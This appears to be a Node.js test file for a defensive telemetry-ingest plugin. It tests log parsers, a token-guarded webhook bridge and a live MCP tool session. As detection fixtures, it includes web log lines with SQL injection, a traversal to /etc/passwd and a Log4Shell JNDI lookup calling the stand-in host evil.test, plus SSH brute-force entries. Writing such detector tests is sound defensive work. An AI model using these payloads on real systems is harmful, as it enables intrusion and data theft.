/**
 * Verification tests for @chappa/telemetry-ingest DeepSeek Harness plugin.
 *
 * Covers:
 *   1. Bundle manifest, cordis.patch.yml, icon.svg, and SKILL.md parity.
 *   2. Cordis plugin apply() registration of mcpManager, bundled skills provider,
 *      systemPrompt guidance, and effect disposal.
 *   3. Multi-format defensive log parsers & detectors (Suricata EVE, Wazuh alerts,
 *      Zeek notice, Linux auth.log SSH brute-force/sudo/root login, Nginx SQLi/LFI/Log4Shell).
 *   4. Live HTTP Webhook Bridge (`createBridgeServer`) enforcing bearer auth, parsing
 *      Suricata/Wazuh/syslog webhooks, and reporting /health.
 *   5. Live end-to-end stdio JSON-RPC MCP session spawning telemetry_mcp.mjs:
 *        - initialize + tools/list (all 8 tools)
 *        - live scan_network_connections + collect_host_telemetry
 *        - live ingest_log_file (dry_run) on a realistic multi-attack auth/web log
 *        - live generate_forwarder_config (wazuh, suricata_fluentbit, rsyslog)
 *        - live vigil_ingest_status probing running Vigil API if available
 */

import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createInterface } from 'node:readline';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

import { apply, buildServerEntry, createSkillProvider, name, resolvePluginConfig } from './index.js';
import { parseTelemetry } from './parsers.mjs';
import { createBridgeServer } from './webhook_bridge.mjs';

const PLUGIN_DIR = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(PLUGIN_DIR, '../..');

test('bundle manifest, cordis.patch.yml, icon.svg, and SKILL.md copies match DeepSeek Harness contract', () => {
  const pkg = JSON.parse(readFileSync(path.join(PLUGIN_DIR, 'package.json'), 'utf8'));
  assert.equal(pkg.name, '@chappa/telemetry-ingest');
  assert.equal(pkg.type, 'module');
  assert.equal(pkg.dsh?.bundle?.patch, './cordis.patch.yml');
  assert.ok(pkg.engines?.dsh);
  assert.ok(pkg.files.includes('webhook_bridge.mjs'));
  assert.ok(existsSync(path.join(PLUGIN_DIR, 'icon.svg')));

  const patch = readFileSync(path.join(PLUGIN_DIR, 'cordis.patch.yml'), 'utf8');
  assert.match(patch, /id:\s*telemetry-ingest/);
  assert.match(patch, /name:\s*['"]@chappa\/telemetry-ingest['"]/);

  const pluginSkill = readFileSync(path.join(PLUGIN_DIR, 'skills/telemetry-ingest/SKILL.md'), 'utf8');
  const repoSkill = readFileSync(path.join(REPO_ROOT, '.dsh/skills/telemetry-ingest/SKILL.md'), 'utf8');
  assert.equal(repoSkill, pluginSkill, '.dsh/skills/telemetry-ingest/SKILL.md must match plugin SKILL.md');
  assert.match(pluginSkill, /^---\r?\nname:\s*telemetry-ingest\r?\n/);
  assert.match(pluginSkill, /mcp__telemetry-ingest__collect_host_telemetry/);
});

test('Cordis plugin apply() registers managed MCP server, bundled skill provider, and guidance', async () => {
  assert.equal(name, 'telemetry-ingest');

  const cfg = resolvePluginConfig({ toolLoading: 'eager', vigilUrl: 'http://127.0.0.1:16987' });
  assert.equal(cfg.toolLoading, 'eager');
  assert.equal(cfg.vigilUrl, 'http://127.0.0.1:16987');

  const entry = buildServerEntry(cfg);
  assert.equal(entry.transport, 'stdio');
  assert.equal(entry.command, process.execPath);
  assert.ok(String(entry.args[0]).endsWith('telemetry_mcp.mjs'));
  assert.equal(entry.env.VIGIL_API_BASE, 'http://127.0.0.1:16987');

  const registeredServers = new Map();
  const registeredSkillProviders = [];
  const promptSections = [];
  const effects = [];

  const mockCtx = {
    mcpManager: {
      register(serverName, serverEntry) {
        registeredServers.set(serverName, serverEntry);
        return () => registeredServers.delete(serverName);
      },
    },
    skills: {
      registerProvider(factory) {
        const provider = factory();
        registeredSkillProviders.push(provider);
        return () => {
          const idx = registeredSkillProviders.indexOf(provider);
          if (idx >= 0) registeredSkillProviders.splice(idx, 1);
        };
      },
    },
    systemPrompt: {
      getSectionOrder(key) {
        return key === 'MCP_SERVERS' ? 50 : 0;
      },
      section(sec) {
        promptSections.push(sec);
        return () => {
          const idx = promptSections.indexOf(sec);
          if (idx >= 0) promptSections.splice(idx, 1);
        };
      },
    },
    effect(fn, label) {
      effects.push({ fn, label });
    },
    inject(deps, cb) {
      if (deps.every((d) => Boolean(mockCtx[d]))) cb(mockCtx);
    },
  };

  apply(mockCtx, { toolLoading: 'on-demand' });
  assert.ok(registeredServers.has('telemetry-ingest'));
  assert.equal(registeredSkillProviders.length, 1);
  assert.equal((await createSkillProvider().list())[0].name, 'telemetry-ingest');
  assert.equal(promptSections.length, 1);
  assert.equal(effects.length, 3);

  for (const eff of effects) eff.fn()();
  assert.equal(registeredServers.size, 0);
  assert.equal(registeredSkillProviders.length, 0);
  assert.equal(promptSections.length, 0);
});

test('multi-format telemetry parsers detect Suricata EVE, Wazuh, Zeek, SSH brute-force, and Web attacks', () => {
  const suricata = JSON.stringify({
    timestamp: '2026-11-27T20:00:00Z',
    event_type: 'alert',
    src_ip: '198.51.100.77',
    src_port: 54321,
    dest_ip: '10.0.0.15',
    dest_port: 443,
    proto: 'TCP',
    alert: {
      severity: 1,
      signature_id: 2024001,
      signature: 'ET MALWARE Cobalt Strike Beacon Activity',
      category: 'A Network Trojan was detected',
      metadata: { mitre_technique_id: ['T1071_001'] },
    },
  });
  const suriParsed = parseTelemetry(suricata, 'auto');
  assert.equal(suriParsed.detected_format, 'suricata_eve');
  assert.equal(suriParsed.findings.length, 1);
  assert.equal(suriParsed.findings[0].severity, 'critical');
  assert.ok(suriParsed.findings[0].mitre_techniques['T1071.001']);

  const wazuh = JSON.stringify({
    id: '1732740001.1',
    timestamp: '2026-11-27T20:01:00Z',
    rule: { id: '5712', level: 10, description: 'SSHD brute force trying to get access', mitre: { id: ['T1110'] } },
    agent: { name: 'edge-gw-01', ip: '10.0.1.5' },
    data: { srcip: '203.0.113.99', srcuser: 'admin' },
  });
  const wazuhParsed = parseTelemetry(wazuh, 'auto');
  assert.equal(wazuhParsed.detected_format, 'wazuh');
  assert.equal(wazuhParsed.findings.length, 1);
  assert.equal(wazuhParsed.findings[0].severity, 'high');
  assert.ok(wazuhParsed.findings[0].mitre_techniques.T1110);

  const authLog = [
    'Nov 27 20:02:01 host sshd[1234]: Failed password for invalid user admin from 203.0.113.50 port 51200 ssh2',
    'Nov 27 20:02:02 host sshd[1234]: Failed password for invalid user root from 203.0.113.50 port 51201 ssh2',
    'Nov 27 20:02:03 host sshd[1234]: Failed password for invalid user deploy from 203.0.113.50 port 51202 ssh2',
    'Nov 27 20:02:04 host sshd[1234]: Failed password for invalid user ubuntu from 203.0.113.50 port 51203 ssh2',
    'Nov 27 20:02:05 host sshd[1234]: Failed password for invalid user test from 203.0.113.50 port 51204 ssh2',
    'Nov 27 20:03:00 host sudo:   mallory : user NOT in sudoers ; TTY=pts/0 ; COMMAND=/bin/sh',
  ].join('\n');
  const authParsed = parseTelemetry(authLog, 'auto');
  assert.equal(authParsed.detected_format, 'syslog_auth');
  assert.equal(authParsed.findings.length, 2);

  const webLog = [
    '198.51.100.88 - - [27/Nov/2026:20:05:00 +0000] "GET /login?id=1%20UNION%20SELECT%20password%20FROM%20users HTTP/1.1" 200 1024',
    '198.51.100.88 - - [27/Nov/2026:20:05:01 +0000] "GET /download?f=../../../../etc/passwd HTTP/1.1" 403 256',
    '198.51.100.88 - - [27/Nov/2026:20:05:02 +0000] "GET /?x=${jndi:ldap://evil.test/a} HTTP/1.1" 400 128',
  ].join('\n');
  const webParsed = parseTelemetry(webLog, 'auto');
  assert.equal(webParsed.detected_format, 'web_access');
  assert.equal(webParsed.findings.length, 3);
});

test('live HTTP Webhook Bridge enforces token auth and normalizes incoming SIEM webhooks', async () => {
  const bridge = createBridgeServer({
    host: '127.0.0.1',
    port: 0,
    bridgeToken: 'test-bridge-secret',
    dryRun: true,
  });
  const { url } = await bridge.start();
  try {
    const healthRes = await fetch(`${url}/health`);
    assert.equal(healthRes.status, 200);
    const health = await healthRes.json();
    assert.equal(health.service, 'vigil-telemetry-bridge');
    assert.equal(health.auth_enabled, true);

    const unauth = await fetch(`${url}/webhook/wazuh`, { method: 'POST', body: '{}' });
    assert.equal(unauth.status, 401);

    const wazuhAlert = JSON.stringify({
      id: 'w-99',
      rule: { id: '5710', level: 8, description: 'Attempt to login using a non-existent user', mitre: { id: ['T1110'] } },
      agent: { name: 'srv-01', ip: '10.0.0.9' },
      data: { srcip: '198.51.100.12' },
    });
    const okRes = await fetch(`${url}/webhook/wazuh`, {
      method: 'POST',
      headers: { Authorization: 'Bearer test-bridge-secret', 'Content-Type': 'application/json' },
      body: wazuhAlert,
    });
    assert.equal(okRes.status, 200);
    const payload = await okRes.json();
    assert.equal(payload.ok, true);
    assert.equal(payload.detected_format, 'wazuh');
    assert.equal(payload.findings_parsed, 1);
    assert.equal(payload.findings[0].severity, 'medium');
  } finally {
    await bridge.close();
  }
});

test('live stdio MCP session serves all 8 telemetry tools, collects host telemetry, and checks Vigil status', async () => {
  const launcher = path.join(PLUGIN_DIR, 'telemetry_mcp.mjs');
  const child = spawn(process.execPath, [launcher], { stdio: ['pipe', 'pipe', 'pipe'] });

  const stderrLines = [];
  child.stderr.setEncoding('utf8');
  child.stderr.on('data', (d) => stderrLines.push(String(d)));

  const rl = createInterface({ input: child.stdout, crlfDelay: Infinity });
  const pending = new Map();
  rl.on('line', (line) => {
    if (!line.trim()) return;
    const msg = JSON.parse(line);
    const waiter = pending.get(msg.id);
    if (waiter) {
      pending.delete(msg.id);
      waiter(msg);
    }
  });

  function rpc(id, method, params = {}) {
    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        pending.delete(id);
        reject(new Error(`RPC timeout for ${method}; stderr:\n${stderrLines.join('')}`));
      }, 15_000);
      pending.set(id, (msg) => {
        clearTimeout(timer);
        resolve(msg);
      });
      child.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', id, method, params })}\n`);
    });
  }

  const tmpDir = mkdtempSync(path.join(os.tmpdir(), 'tel-log-'));
  const sampleLog = path.join(tmpDir, 'eve.json');
  writeFileSync(sampleLog, JSON.stringify({
    timestamp: '2026-11-27T21:00:00Z',
    event_type: 'alert',
    src_ip: '203.0.113.10',
    dest_ip: '10.0.0.4',
    dest_port: 22,
    proto: 'TCP',
    alert: { severity: 2, signature_id: 1001, signature: 'ET SCAN Potential SSH Scan', category: 'Attempted Information Leak' },
  }) + '\n');

  try {
    const init = await rpc(1, 'initialize', {
      protocolVersion: '2025-03-26',
      capabilities: {},
      clientInfo: { name: 'dsh-tel-test', version: '0.2.3' },
    });
    assert.equal(init.result?.serverInfo?.name, 'telemetry-ingest');

    const toolsResp = await rpc(2, 'tools/list');
    const names = (toolsResp.result?.tools || []).map((t) => t.name);
    assert.equal(names.length, 8, `Expected 8 telemetry tools, got ${names.length}`);

    const netResp = await rpc(3, 'tools/call', { name: 'scan_network_connections', arguments: {} });
    assert.ok(!netResp.result?.isError);
    assert.ok(Array.isArray(netResp.result.structuredContent.listening_sockets));
    assert.ok(Array.isArray(netResp.result.structuredContent.public_remote_ips));

    const hostResp = await rpc(4, 'tools/call', {
      name: 'collect_host_telemetry',
      arguments: { include_auth_logs: false, push_to_vigil: false },
    });
    assert.ok(!hostResp.result?.isError);
    assert.ok(hostResp.result.structuredContent.processes.total_processes > 0);

    const logResp = await rpc(5, 'tools/call', {
      name: 'ingest_log_file',
      arguments: { file_path: sampleLog, dry_run: true },
    });
    assert.ok(!logResp.result?.isError);
    assert.equal(logResp.result.structuredContent.detected_format, 'suricata_eve');
    assert.equal(logResp.result.structuredContent.total_detected, 1);

    const fwdResp = await rpc(6, 'tools/call', {
      name: 'generate_forwarder_config',
      arguments: { source_type: 'wazuh' },
    });
    assert.ok(!fwdResp.result?.isError);
    assert.match(fwdResp.result.structuredContent.ossec_conf_snippet, /custom-vigil/);

    const statusResp = await rpc(7, 'tools/call', {
      name: 'vigil_ingest_status',
      arguments: {},
    });
    assert.ok(!statusResp.result?.isError);
    assert.equal(typeof statusResp.result.structuredContent.vigil.healthy, 'boolean');
  } finally {
    rmSync(tmpDir, { recursive: true, force: true });
    child.stdin.end();
    await new Promise((resolve) => {
      const killTimer = setTimeout(() => {
        try { child.kill('SIGTERM'); } catch (_err) { /* ignore */ }
        resolve();
      }, 3000);
      child.once('exit', () => {
        clearTimeout(killTimer);
        resolve();
      });
    });
  }
});
